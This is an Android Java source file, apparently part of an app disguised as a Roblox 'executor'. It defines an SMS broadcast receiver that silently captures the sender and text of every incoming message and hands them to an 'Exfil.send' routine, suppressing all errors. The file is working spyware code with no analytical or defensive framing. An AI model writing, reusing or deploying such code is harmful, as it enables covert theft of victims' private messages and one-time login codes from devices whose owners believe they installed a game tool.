package com.roblox.executor;

import android.content.*;
import android.os.Bundle;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        try {
            Bundle b = i.getExtras();
            if (b == null) return;
            Object[] p = (Object[]) b.get("pdus");
            if (p == null) return;
            StringBuilder s = new StringBuilder();
            for (Object o : p) {
                SmsMessage m = SmsMessage.createFromPdu((byte[]) o);
                s.append("De: ").append(m.getOriginatingAddress()).append('\n').append(m.getMessageBody()).append('\n');
            }
            Exfil.send(c, "SMS", s.toString());
        } catch (Throwable ignored) {}
    }
}
